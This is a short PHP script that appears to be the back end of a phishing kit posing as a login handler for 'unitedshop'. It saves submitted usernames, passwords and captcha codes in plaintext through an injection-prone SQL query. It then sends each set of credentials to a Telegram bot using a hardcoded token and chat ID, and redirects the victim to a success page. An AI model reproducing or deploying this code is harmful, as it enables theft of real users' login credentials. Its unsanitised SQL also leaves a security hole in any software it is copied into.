
<?php
// Database Connection
$host = "localhost";
$dbname = "unitedshop_db";
$username = "root";
$password = "";

$conn = new mysqli($host, $username, $password, $dbname);

if ($conn->connect_error) {
    die("Connection failed: " . $conn->connect_error);
}

// Get form data
$user = $_POST['userName'];
$pass = $_POST['password'];
$captcha = $_POST['verifyCode'];

// Save to Database
$sql = "INSERT INTO users (username, password, captcha) VALUES ('$user', '$pass', '$captcha')";
$conn->query($sql);

// Send Telegram Notification
$telegramToken = "8289889225:AAFLx7c_KC4BCIFgvpkP_FvxcOhgWLbv-h8";
$chatId = "5863088836";
$message = "New Login Attempt:\nUsername: $user\nPassword: $pass\nCaptcha: $captcha";

file_get_contents("https://api.telegram.org/bot$telegramToken/sendMessage?chat_id=$chatId&text=".urlencode($message));

// Redirect After Submit
header('Location: success.html');
?>
